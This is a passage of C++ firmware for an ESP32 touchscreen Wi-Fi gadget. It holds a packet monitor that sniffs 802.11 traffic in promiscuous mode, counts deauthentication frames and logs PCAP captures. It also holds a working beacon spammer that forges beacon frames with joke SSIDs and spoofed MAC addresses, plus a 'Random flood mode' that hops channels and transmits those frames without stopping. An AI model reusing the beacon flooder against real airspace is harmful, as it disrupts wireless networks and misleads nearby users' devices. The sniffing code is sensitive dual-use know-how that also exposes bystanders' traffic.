  double tattenuation = max_k / 127.0;
  if (tattenuation > attenuation) attenuation = tattenuation;

  s_ptmFramePkts = __atomic_load_n(&tmpPacketCounter, __ATOMIC_RELAXED);
  tft.setTextColor(TFT_WHITE);
  tft.setTextSize(1);
  tft.setTextFont(1);
  tft.fillRect(30, 20, 130, 16, kPtmToolbarBg);
  tft.setCursor(35, 24);
  tft.print("Ch:");
  tft.print(ch);
  tft.setCursor(80, 24);
  tft.print("Packet:");
  tft.print(s_ptmFramePkts);
  delay(10); // upstream frame pacing
  return true;
}

esp_err_t event_handler(void* ctx, void* event) { // legacy stub, unused on IDF5
  return ESP_OK;
}

void wifi_promiscuous(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!buf) return; // Mark 1.31 callback length/null guards
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  if (pkt->rx_ctrl.sig_len < 24) return; // need full 802.11 header
  wifi_pkt_rx_ctrl_t ctrl = (wifi_pkt_rx_ctrl_t)pkt->rx_ctrl;

  if (type == WIFI_PKT_MGMT && (pkt->payload[0] == 0xA0 || pkt->payload[0] == 0xC0 ))
    __atomic_add_fetch(&deauths, 1u, __ATOMIC_RELAXED);

  if (type == WIFI_PKT_MISC) return;
  __atomic_add_fetch(&tmpPacketCounter, 1u, __ATOMIC_RELAXED); // reaudit 7 atomic
  __atomic_add_fetch(&rssiSum, (int)ctrl.rssi, __ATOMIC_RELAXED);
  if (ctrl.sig_len > SNAP_LEN) { pcapDropped++; return; }
  const uint16_t packetLength = (uint16_t)ctrl.sig_len;

  if (!pcapEnabled || !pcapFile || !pcapFreeQ || !pcapWriteQ || !pcapPool) return;

  uint8_t slotIdx;
  if (xQueueReceive(pcapFreeQ, &slotIdx, 0) != pdTRUE) {
    pcapDropped++;
    return;
  }

  if (slotIdx >= PCAP_POOL_SIZE) {

    pcapDropped++;
    return;
  }

  PcapSlot& s = pcapPool[slotIdx];

  const int64_t nowUs = esp_timer_get_time();
  s.hdr.ts_sec  = (uint32_t)(nowUs / 1000000LL);
  s.hdr.ts_usec = (uint32_t)(nowUs % 1000000LL);

  const uint16_t freq = pcapChannelToFreqMHz((uint8_t)ctrl.channel);
  RadiotapHdr16 rt{};
  rt.it_version = 0;
  rt.it_pad = 0;
  rt.it_len = RADIOTAP_LEN;
  rt.it_present = RADIOTAP_PRESENT;
  rt.flags = 0;
  rt.pad2 = 0;
  rt.chan_freq = freq;
  rt.chan_flags = pcapChannelFlags(freq);
  rt.dbm_antsignal = (int8_t)ctrl.rssi;
  rt.antenna = 0;
  rt.mcs_known = 0;
  rt.mcs_flags = 0;
  rt.mcs = 0;

#if !defined(BOARD_NM_CYD_C5)
  /* C5 rx_ctrl has no sig_mode/mcs fields; radiotap MCS stays unknown. */
  if (ctrl.sig_mode == 1) {

    rt.mcs_known =
      (1u << 0) |
      (1u << 1) |
      (1u << 2) |
      (1u << 4) |
      (1u << 5);

    const uint8_t bw = (ctrl.cwb ? 1 : 0);
    rt.mcs_flags |= (bw & 0x3);
    if (ctrl.sgi) rt.mcs_flags |= (1u << 2);
    if (ctrl.fec_coding) rt.mcs_flags |= (1u << 4);
    if (ctrl.stbc) rt.mcs_flags |= (1u << 5);

    rt.mcs = ctrl.mcs;
  }

#endif
  const uint16_t totalLen = (uint16_t)(RADIOTAP_LEN + packetLength);
  s.hdr.incl_len = totalLen;
  s.hdr.orig_len = totalLen;
  s.caplen = totalLen;
  memcpy(s.data, &rt, RADIOTAP_LEN);
  memcpy(s.data + RADIOTAP_LEN, pkt->payload, packetLength);

  if (xQueueSend(pcapWriteQ, &slotIdx, 0) != pdTRUE) {

    xQueueSend(pcapFreeQ, &slotIdx, 0);
    pcapDropped++;
    return;
  }
}

void setChannel(int newChannel) {
  // Mark 1.25: 5 GHz passive monitor on C5. Ch+/- steps through
  // 2.4 GHz 1-13 then 5 GHz UNII channels (promiscuous RX only).
#if defined(BOARD_NM_CYD_C5)
  static const uint8_t kChans[] = {1,2,3,4,5,6,7,8,9,10,11,12,13,
    36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,
    149,153,157,161,165};
  const int n = (int)(sizeof(kChans) / sizeof(kChans[0]));
  int idx = 0;
  for (int i = 0; i < n; i++) if (kChans[i] == ch) { idx = i; break; }
  if (newChannel > (int)ch) idx = (idx + 1) % n;
  else if (newChannel < (int)ch) idx = (idx + n - 1) % n;
  ch = kChans[idx];
#else
  if (newChannel > MAX_CH) ch = 1;
  else if (newChannel < 1) ch = MAX_CH; // Mark 1.34 wrap (was stuck at 1)
  else ch = newChannel;
#endif

  { // Mark 1.34: NVS write only when the stored channel changes
    static int s_savedCh = -1;
    if ((int)ch != s_savedCh) {
      preferences.begin("packetmonitor32", false);
      if (preferences.getUInt("channel", 0) != ch)
        preferences.putUInt("channel", ch);
      preferences.end();
      s_savedCh = (int)ch;
    }
  }

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_rx_cb(&wifi_promiscuous);
  esp_wifi_set_promiscuous(true);
  // Mark 1.34: loop need not re-apply a channel setChannel just set
  // (double promiscuous toggle per Ch+/- press). Only when the radio
  // is up: ptmSetup calls setChannel before STA init, and the first
  // ptmLoop must still apply channel+promiscuous for real.
  if (s_ptmHwReady) s_ptmAppliedCh = (int)ch;
}

static bool uiDrawn = false;

void runUI() {
#define SCREEN_WIDTH  240
#define SCREEN_HEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 3

  static int iconX[ICON_NUM] = {170, 210, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;

  static const unsigned char* icons[ICON_NUM] = {
    bitmap_icon_sort_up_plus,
    bitmap_icon_sort_down_minus,
    bitmap_icon_go_back
  };

  if (!uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, kPtmToolbarBg);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    uiDrawn = true;
  }

  // Mark 1.34: channel/packet toolbar text is drawn only by
  // do_sampling_FFT (upstream). The 1.25 "CH x 5GHz" label here was
  // a second writer of the same rect and flickered against it.
  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;

  if (animationState > 0 && millis() - lastAnimationTime >= 150) {
    if (animationState == 1) {
      tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      animationState = 2;
    } else if (animationState == 2) {
      animationState = 0;
      activeIcon = -1;
    }
    lastAnimationTime = millis();
  }

  static unsigned long lastTouchCheck = 0;
  const unsigned long touchCheckInterval = 50;

  if (millis() - lastTouchCheck >= touchCheckInterval) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {

              if (i == 2) {
                soundPlay(SoundFx::Back);
                feature_exit_requested = true;
              } else {
                soundPlay(SoundFx::Select);
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();

                switch (i) {
                  case 0: setChannel(ch + 1); break;
                  case 1: setChannel(ch - 1); break;
                }
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

static void ptmDrawWaitCard() {
  constexpr int kPad = 14;
  constexpr int kRadius = 8;
  constexpr int kBodyTop = 40;
  const int contentBottom = touchNavContentBottomY();
  const int bodyH = contentBottom - kBodyTop;
  if (bodyH > 0) {
    tft.fillRect(0, kBodyTop, tft.width(), bodyH, TFT_BLACK);
  }

  const int cardW = tft.width() - 2 * kPad;
  const int cardH = 96;
  const int cardX = kPad;
  int cardY = kBodyTop + (bodyH - cardH) / 2;
  if (cardY < kBodyTop + 4) {
    cardY = kBodyTop + 4;
  }

  tft.fillRoundRect(cardX, cardY, cardW, cardH, kRadius, UI_FG);
  tft.drawRoundRect(cardX, cardY, cardW, cardH, kRadius, UI_LINE);

  constexpr int kTitleH = 26;
  tft.drawFastHLine(cardX + 8, cardY + kTitleH, cardW - 16, UI_LINE);

  tft.setTextDatum(MC_DATUM);
  tft.setTextFont(2);
  tft.setTextColor(FEATURE_TEXT, UI_FG);
  tft.drawString("Please Wait", cardX + cardW / 2, cardY + 14);

  tft.setTextFont(1);
  tft.setTextColor(UI_TEXT, UI_FG);
  tft.drawString("802.11 monitor - standby", cardX + cardW / 2, cardY + 44);
  tft.setTextColor(UI_WARN, UI_FG);
  tft.drawString("Initializing [do not exit]", cardX + cardW / 2, cardY + 62);
  tft.setTextDatum(TL_DATUM);
  tft.setTextFont(1);
  tft.setTextSize(1);
  tft.setTextColor(UI_TEXT, FEATURE_BG);
}

void exit() { // Mark 1.31 idempotent, dispatcher-called unconditionally
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  delay(20); // let any in-flight callback finish before queues die
  pcapStop();
  s_ptmHwReady = false;
  s_ptmAppliedCh = -1; // Mark 1.31 force channel/promiscuous re-apply

  __atomic_store_n(&tmpPacketCounter, 0u, __ATOMIC_RELAXED);
  __atomic_store_n(&deauths, 0u, __ATOMIC_RELAXED);
  __atomic_store_n(&rssiSum, 0, __ATOMIC_RELAXED);
  ptmResetGraphHistory(); // reaudit 7
  wifiRadioResetForMenu();
  wifiFeatureLog("PacketMonitor", "exit");
}

void ptmSetup() {
  if (!wifiHeapGuardOk("PacketMonitor")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  setTouchNavLabels("Ch-", nullptr, "Exit", nullptr, "Ch+");
  s_ptmHwReady = false;

#if HAS_PCF8574_BUTTONS
  pcf.pinMode(BTN_UP, INPUT_PULLUP);
  pcf.pinMode(BTN_DOWN, INPUT_PULLUP);
  pcf.pinMode(BTN_LEFT, INPUT_PULLUP);
  pcf.pinMode(BTN_RIGHT, INPUT_PULLUP);
#endif

  featureClearContent(FEATURE_BG);

  {
    float vBat = currentBatteryVoltage;
    if (vBat < 0.05f) {
      vBat = readBatteryVoltage();
    }
    drawStatusBar(vBat, true);
  }
  redrawTouchButtonBar();

  setupTouchscreen();

  sampling_period_us = round(1000000 * (1.0 / samplingFrequency));

  for (int i = 0; i < 32; i++) {
    palette_red[i] = i / 2;
    palette_green[i] = 0;
    palette_blue[i] = i;
  }
  for (int i = 32; i < 64; i++) {
    palette_red[i] = i / 2;
    palette_green[i] = 0;
    palette_blue[i] = 63 - i;
  }
#if MORTALDIV_FFT_PALETTE_SIZE > 64
  for (int i = 64; i < 96; i++) {
    palette_red[i] = 31;
    palette_green[i] = (i - 64) * 2;
    palette_blue[i] = 0;
  }
  for (int i = 96; i < 128; i++) {
    palette_red[i] = 31;
    palette_green[i] = 63;
    palette_blue[i] = i - 96;
  }
#endif
  for (int i = 0; i < 128; i++) { // Mark 1.33 palette LUT (audit 41)
    palette_lut[i] = (uint16_t)((palette_red[i] << 11) | (palette_green[i] << 5) | palette_blue[i]);
  }
  attenuation = 10; // Mark 1.33 reset on entry (audit 5: was monotonic forever)
  epoch = 0;
  ptmResetGraphHistory(); // reaudit 7 history/counter fresh per entry
  memset(pkts, 0, sizeof(pkts));
  __atomic_store_n(&tmpPacketCounter, 0u, __ATOMIC_RELAXED);
  __atomic_store_n(&deauths, 0u, __ATOMIC_RELAXED);
  __atomic_store_n(&rssiSum, 0, __ATOMIC_RELAXED);

  preferences.begin("packetmonitor32", false);
  ch = preferences.getUInt("channel", 1);
  preferences.end();
  setChannel((int)ch); // Mark 1.25 validate (incl. 5GHz list)

  uiDrawn = false;
  runUI();

  /* Radio + PCAP init runs on first loop; show a short wait hint on the body. */
  ptmDrawWaitCard();
  redrawTouchButtonBar();
}

void ptmLoop() {

  if (!s_ptmHwReady) {
    if (!ptmStartRadioAndPcapOnce()) { // reaudit 5: exit, no flat graph
      delay(900); // let the error box be read
      feature_exit_requested = true;
      return;
    }
    s_ptmHwReady = true;
    constexpr int kPtmWaitBodyTop = 40;
    const int bodyH = wifiContentBottom() - kPtmWaitBodyTop;
    if (bodyH > 0) {
      tft.fillRect(0, kPtmWaitBodyTop, tft.width(), bodyH, TFT_BLACK);
    }
  }

  if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    soundPlay(SoundFx::Back);
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr); // Mark 1.33 null cb before queues die (audit 20)
    delay(20); // let any in-flight callback finish
    if (pcapPacketsWritten || pcapDropped) {
      Serial.printf("[PCAP] PacketMonitor stopped. written=%lu dropped=%lu\n",
                    (unsigned long)pcapPacketsWritten, (unsigned long)pcapDropped);
    }
    pcapStop();
    feature_exit_requested = true;
    return;
  }

  runUI();
  if (feature_exit_requested) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr); // Mark 1.33 audit 20
    delay(20);
    if (pcapPacketsWritten || pcapDropped) {
      Serial.printf("[PCAP] PacketMonitor stopped. written=%lu dropped=%lu\n",
                    (unsigned long)pcapPacketsWritten, (unsigned long)pcapDropped);
    }
    pcapStop();
    return;
  }
  updateStatusBar();

  { // Mark 1.25 set channel/promiscuous only on change
    // Mark 1.31: s_ptmAppliedCh is file-scope, reset in setup/exit
    if ((int)ch != s_ptmAppliedCh) {
      esp_err_t ce = esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      Serial.printf("[ptm] ch=%u set_channel=%s\n", ch, esp_err_to_name(ce));
      esp_err_t pe = esp_wifi_set_promiscuous_rx_cb(&wifi_promiscuous);
      if (pe == ESP_OK) pe = esp_wifi_set_promiscuous(true);
      if (ce != ESP_OK || pe != ESP_OK) { // reaudit 5 checked, exit cleanly
        wifiShowRadioError("Packet Monitor", "monitor mode");
        delay(900);
        feature_exit_requested = true;
        return;
      }
      s_ptmAppliedCh = (int)ch;
    }
  }

  if (pcapEnabled && pcapFile && pcapWriteQ && pcapFreeQ) {
    uint8_t slotIdx;

    uint16_t drained = 0;
    while (drained < 12 && xQueueReceive(pcapWriteQ, &slotIdx, 0) == pdTRUE) {
      if (slotIdx < PCAP_POOL_SIZE) {
        PcapSlot& s = pcapPool[slotIdx];
        const size_t wroteHdr = pcapFile.write((const uint8_t*)&s.hdr, sizeof(s.hdr));
        const size_t wrotePkt = pcapFile.write(s.data, s.caplen);
        if (wroteHdr == sizeof(s.hdr) && wrotePkt == s.caplen) {
          pcapPacketsWritten++;
        } else {

          pcapDisableAndCloseFile();
        }
      }
      xQueueSend(pcapFreeQ, &slotIdx, 0);
      drained++;
    }

    const uint32_t now = millis();
    if (pcapFile && (now - pcapLastFlushMs) > 1000) {
      pcapFile.flush();
      pcapLastFlushMs = now;
    }
  }

  tft.drawFastHLine(0, 90, 240, UI_LINE);
  tft.drawFastHLine(0, 19, 240, UI_LINE);

  const bool ptmFrame = do_sampling_FFT(); // Mark 1.34 upstream pacing inside
  { static uint32_t s_ptmSndMs = 0; // Mark 1.31 soft scan tick ~1.6s
    if (millis() - s_ptmSndMs > 1600) { s_ptmSndMs = millis(); soundPlay(SoundFx::Radar); } }
  if (ptmFrame) {
    epoch++; // upstream wrap (rows past the nav bar are clipped)
    if (epoch >= (unsigned)tft.width()) epoch = 0;
  }
  delay(10); // upstream loop pacing

  static uint32_t lastButtonTime = 0;
  const uint32_t debounceDelay = 200;

  bool leftButtonState = isButtonPressed(BTN_LEFT);
  bool rightButtonState = isButtonPressed(BTN_RIGHT);

  uint32_t currentTime = millis();

  if (leftButtonState && !btnLeftPressed && (currentTime - lastButtonTime > debounceDelay)) {
    btnLeftPressed = true;
    setChannel(ch - 1);
    lastButtonTime = currentTime;
  } else if (!leftButtonState) {
    btnLeftPressed = false;
  }

  if (rightButtonState && !btnRightPressed && (currentTime - lastButtonTime > debounceDelay)) {
    btnRightPressed = true;
    setChannel(ch + 1);
    lastButtonTime = currentTime;
  } else if (!rightButtonState) {
    btnRightPressed = false;
  }

  if (ptmFrame) { // upstream: pkts=tmpPacketCounter; tmpPacketCounter=0
    pkts[MAX_X - 1] = s_ptmFramePkts;
    __atomic_store_n(&tmpPacketCounter, 0u, __ATOMIC_RELAXED);
    __atomic_store_n(&deauths, 0u, __ATOMIC_RELAXED);
    __atomic_store_n(&rssiSum, 0, __ATOMIC_RELAXED);
  }
  }
}

namespace BeaconSpammer {

bool btnLeftPress;
bool btnRightPress;
bool btnSelectPress;
bool btnDownPress;

static const char* ssidList[] = {
  "404_SSID_Not_Found", "Free_WiFi_Promise", "PrettyFlyForAWiFi", "Wi-Fight_The_Power",
  "Tell_My_WiFi_LoveHer", "Wu-Tang_LAN", "LAN_of_the_Free", "No_More_Data",
  "Panic!_At_the_WiFi", "HideYoKidsHideYoWiFi", "Definitely_Not_A_Spy", "Click_and_Die",
  "DropItLikeItsHotspot", "Loading...", "I_AM_Watching_You", "Why_Tho?",
  "Get_Your_Own_WiFi", "NSA_Surveillance_Van", "WiFi_Fairy", "Undercover_Potato",
  "TheLANBeforeTime", "ItHurtsWhen_IP", "IPFreely", "NoInternetHere",
  "LookMaNoCables", "Router?IHardlyKnewHer", "ShutUpAndConnect", "Mom_UseThisOne",
  "Not_for_You", "OopsAllSSID", "ItsOver9000", "Bob's_Wifi_Burgers",
  "Overclocked_Toaster", "Pikachu_Used_WiFi", "Cheese_Bandit", "Quantum_Tunnel",
  "Meme_LANd"
};

static const int ssidCount = sizeof(ssidList) / sizeof(ssidList[0]);

uint8_t spamchannel = 1;
bool    spam        = false;
int     y_offset    = 20;

static constexpr int kSpamBodyTop = 37;
static constexpr int kMaxChannel = 13;
static uint8_t s_ssidIdx = 0;
static uint8_t s_beaconPkt[128];
static bool s_spamApUp = false; // reaudit 10: AP only while spamming
static bool spamStartRadio() {
  if (s_spamApUp) return true;
  if (!wifiModeChecked(WIFI_AP, "BeaconSpammer") ||
      !wifiSoftApChecked(".", nullptr, spamchannel, 1, 4, "BeaconSpammer")) {
    wifiShowRadioError("Beacon Spam", "AP start");
    return false;
  }
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_set_promiscuous(true);
  s_spamApUp = true;
  return true;
}
static void spamStopRadio() {
  if (!s_spamApUp) return;
  s_spamApUp = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
}

static bool spamYFits(int y, int h = 10) {
  return y + h <= wifiContentBottom();
}

static int spamMaxListLines() {
  const int startY = 130 + y_offset;
  const int lineH = 10;
  const int avail = wifiContentBottom() - startY;
  if (avail <= 0) {
    return 0;
  }
  return avail / lineH;
}

static void spamClearBody() {
  const int bodyH = wifiContentBottom() - kSpamBodyTop;
  if (bodyH > 0) {
    tft.fillRect(0, kSpamBodyTop, tft.width(), bodyH, TFT_BLACK);
  }
}

static void spamDrawIdleHint() {
  if (!spamYFits(30 + y_offset, 10)) {
    return;
  }
  tft.setTextFont(1);
  tft.setTextSize(1);
  tft.setTextColor(UI_WARN, FEATURE_BG);
  tft.setCursor(2, 30 + y_offset);
  tft.print("[!] Press [UP] to start");
}

static void spamUpdateNavLabels() {
  if (!featureHasTouchNavBar()) {
    return;
  }
  setTouchNavLabels("Ch-", "Flood", "Exit", spam ? "Stop" : "Start", "Ch+");
  redrawTouchButtonBar();
}

static void spamRedrawChrome() {
  tft.drawFastHLine(0, 19, tft.width(), UI_LINE);
  tft.drawFastHLine(0, 35, tft.width(), UI_LINE);
}

static void spamDrawToolbarStatus() {
  tft.setTextFont(1);
  tft.fillRect(35, 20, 95, 16, DARK_GRAY);
  tft.setTextSize(1);

  tft.setTextColor(UI_TEXT, DARK_GRAY);
  tft.setCursor(35, 24);
  tft.print("Ch:");
  tft.setTextColor(UI_ICON, DARK_GRAY);
  tft.print(spamchannel);

  tft.setTextColor(spam ? UI_OK : UI_TEXT, DARK_GRAY);
  tft.setCursor(70, 24);
  tft.print(spam ? "Enabled " : "Disabled");

  spamRedrawChrome();
}

static uint8_t lastSpamChannel = 0xFF;
static bool    lastSpamState   = !false;

// Build a valid beacon with variable SSID length. The old fixed 57-byte template
// assumed SSID len == 6, so longer names overwrote rates/channel and clients
// dropped most frames (only a few APs appeared).
static uint16_t buildSpamBeacon(const char* ssid, uint8_t channel, uint8_t* out,
                                uint16_t outMax, const uint8_t mac[6]) {
  if (!ssid || !out || !mac || outMax < 64) {
    return 0;
  }
  const uint8_t ssidLen = (uint8_t)min((size_t)32, strlen(ssid));
  const uint16_t need = (uint16_t)(24 + 12 + 2 + ssidLen + 10 + 3);
  if (need > outMax) {
    return 0;
  }

  uint16_t pos = 0;
  out[pos++] = 0x80;  // Beacon
  out[pos++] = 0x00;
  out[pos++] = 0x00;
  out[pos++] = 0x00;
  memset(&out[pos], 0xFF, 6);  // DA broadcast
  pos += 6;
  memcpy(&out[pos], mac, 6);   // SA
  pos += 6;
  memcpy(&out[pos], mac, 6);   // BSSID
  pos += 6;
  out[pos++] = 0xc0;  // seq/frag
  out[pos++] = 0x6c;

  // Fixed params: timestamp + beacon interval + capability
  memset(&out[pos], 0, 8);
  pos += 8;
  out[pos++] = 0x64;  // interval 100 TU
  out[pos++] = 0x00;
  out[pos++] = 0x01;  // ESS
  out[pos++] = 0x04;

  out[pos++] = 0x00;  // SSID IE
  out[pos++] = ssidLen;
  memcpy(&out[pos], ssid, ssidLen);
  pos += ssidLen;

  static const uint8_t rates[] = {
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c
  };
  memcpy(&out[pos], rates, sizeof(rates));
  pos += sizeof(rates);

  out[pos++] = 0x03;  // DS Parameter Set
  out[pos++] = 0x01;
  out[pos++] = channel;
  return pos;
}

void handleLeftButton() {
  spamchannel = (spamchannel <= 1) ? kMaxChannel : (uint8_t)(spamchannel - 1);
}

void handleRightButton() {
  spamchannel = (spamchannel >= kMaxChannel) ? 1 : (uint8_t)(spamchannel + 1);
}

void handleSelectButton() {
  spam = !spam;
}

void output() {
  spamClearBody();

  tft.setTextFont(1);
  tft.setTextSize(1);

  auto printLine = [](int y, uint16_t color, const String& text) {
    if (!spamYFits(y, 10)) {
      return;
    }
    tft.setTextColor(color, FEATURE_BG);
    tft.setCursor(2, y);
    tft.print(text);
  };

  printLine(30 + y_offset, UI_WARN, "[!] Preparing");
  for (int i = 0; i < 3; i++) {
    if (spamYFits(30 + y_offset, 10)) {
      tft.print(".");
    }
    delay(random(200, 400));
  }

  {
    const int y = 50 + y_offset;
    if (spamYFits(y, 10)) {
      tft.setTextColor(UI_TEXT, FEATURE_BG);
      tft.setCursor(2, y);
      tft.print("[*] Configuring channel to (");
      tft.setTextColor(UI_ICON, FEATURE_BG);
      tft.print(spamchannel);
      tft.setTextColor(UI_TEXT, FEATURE_BG);
      tft.print(")");
    }
  }
  delay(200);

  printLine(70 + y_offset, UI_WARN, "[!] SSID list ready");
  delay(150);

  printLine(80 + y_offset, UI_WARN, "[!] Cycling all SSIDs");
  delay(150);

  printLine(110 + y_offset, UI_TEXT, "[*] Starting broadcast");
  delay(150);

  const int maxLines = min(ssidCount, min(18, spamMaxListLines()));
  for (int i = 0; i < maxLines; i++) {
    const int y = 130 + i * 10 + y_offset;
    if (!spamYFits(y, 10)) {
      break;
    }
    tft.setTextColor(WHITE, FEATURE_BG);
    tft.setCursor(2, y);
    tft.print("[+] ");
    tft.print(ssidList[i]);
    delay(40);
  }

  maintainTouchNavBar();
}

void spammer() {
  if (!s_spamApUp) return; // reaudit 10 never TX without Start
  if (spamchannel < 1 || spamchannel > kMaxChannel) {
    spamchannel = 1;
  }

  const int idx = s_ssidIdx % ssidCount;
  s_ssidIdx = (uint8_t)((s_ssidIdx + 1) % ssidCount);
  const char* ssid = ssidList[idx];

  // Stable locally-administered MAC per SSID index so phones keep distinct APs.
  uint8_t mac[6] = {
    0x02,
    0xDE,
    0xAD,
    (uint8_t)(0x10 + (idx % 200)),
    (uint8_t)(0x20 + ((idx * 3) % 200)),
    (uint8_t)(0x30 + ((idx * 7) % 200))
  };

  const uint16_t len = buildSpamBeacon(ssid, spamchannel, s_beaconPkt, sizeof(s_beaconPkt), mac);
  if (len == 0) {
    return;
  }

  esp_wifi_set_channel(spamchannel, WIFI_SECOND_CHAN_NONE);
  // Burst a few copies so scanners catch each SSID reliably.
  for (int n = 0; n < 3; n++) {
    (void)esp_wifi_80211_tx(WIFI_IF_AP, s_beaconPkt, len, false);
  }
}

void beaconSpam() {
    uint8_t channel;

    tft.setTextFont(1);
    tft.setTextSize(1);
    spamClearBody();
    if (spamYFits(30 + y_offset, 10)) {
      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(2, 30 + y_offset);
      tft.print("[!!] Random flood mode");
    }
    if (spamYFits(50 + y_offset, 10)) {
      tft.setTextColor(UI_TEXT, FEATURE_BG);
      tft.setCursor(2, 50 + y_offset);
      tft.print("[!!] Press [Select] to exit");
    }
    maintainTouchNavBar();

    delay(300);
    if (!spamStartRadio()) return; // reaudit 10/25 error stays on screen

    uint8_t floodIdx = 0;
    while (true) {
        channel = (uint8_t)random(1, kMaxChannel + 1);
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

        const char* ssid = ssidList[floodIdx % ssidCount];
        floodIdx++;

        uint8_t mac[6] = {
          0x02,
          (uint8_t)random(256),
          (uint8_t)random(256),
          (uint8_t)random(256),
          (uint8_t)random(256),
          (uint8_t)random(256)
        };

        const uint16_t len = buildSpamBeacon(ssid, channel, s_beaconPkt, sizeof(s_beaconPkt), mac);
        if (len > 0) {
          (void)esp_wifi_80211_tx(WIFI_IF_AP, s_beaconPkt, len, false);
          (void)esp_wifi_80211_tx(WIFI_IF_AP, s_beaconPkt, len, false);
          (void)esp_wifi_80211_tx(WIFI_IF_AP, s_beaconPkt, len, false);
        }

        delay(10); // reaudit 10: ~100 hops/s (was ~1000), still floods

      // Mark 1.31: touch exit too (was physical SELECT only = stuck)
      if (isButtonPressed(BTN_SELECT) || featureExitButtonPressed() ||
          feature_exit_requested) {
        break;
      }
      maintainTouchNavBar();
    }
    spamStopRadio(); // reaudit 10: back to idle = radio down
}

static bool uiDrawn = false;

void runUI() {
#define SCREEN_WIDTH  240
#define SCREENHEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 3

  static int iconX[ICON_NUM] = {10, 190, 220};
  static int iconY = STATUS_BAR_Y_OFFSET;

  static const unsigned char* icons[ICON_NUM] = {
    bitmap_icon_go_back,
    bitmap_icon_start,
    bitmap_icon_nuke
  };

  if (!uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, 120, STATUS_BAR_HEIGHT, DARK_GRAY);
    tft.fillRect(120, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH - 120, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    spamRedrawChrome();
    uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;
  static unsigned long lastSpamTime = 0;

  switch (animationState) {
    case 0:
      break;

    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;

    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;

    case 3:
      switch (activeIcon) {
        case 0:
          feature_exit_requested = true;
          animationState = 0;
          activeIcon = -1;
          break;
        case 1:
          handleSelectButton();
          if (spam && spamStartRadio()) { // reaudit 10 AP on Start only
            animationState = 4;
          } else {
            spam = false;
            spamStopRadio();
            animationState = 0;
            activeIcon = -1;
          }
          break;
        case 2:
          beaconSpam();
          animationState = 0;
          activeIcon = -1;
          break;
      }
      break;

    case 4:
      if (spam) {
        if (millis() - lastSpamTime >= 10) {
          spammer();
          lastSpamTime = millis();
        }
      } else {
        animationState = 0;
        activeIcon = -1;
      }
      break;
  }

  static unsigned long lastTouchCheck = 0;
  const unsigned long touchCheckInterval = 50;

  if (millis() - lastTouchCheck >= touchCheckInterval) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {

              if (i == 0) {
                soundPlay(SoundFx::Back);
                feature_exit_requested = true;
              } else {
                soundPlay(SoundFx::Select);
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
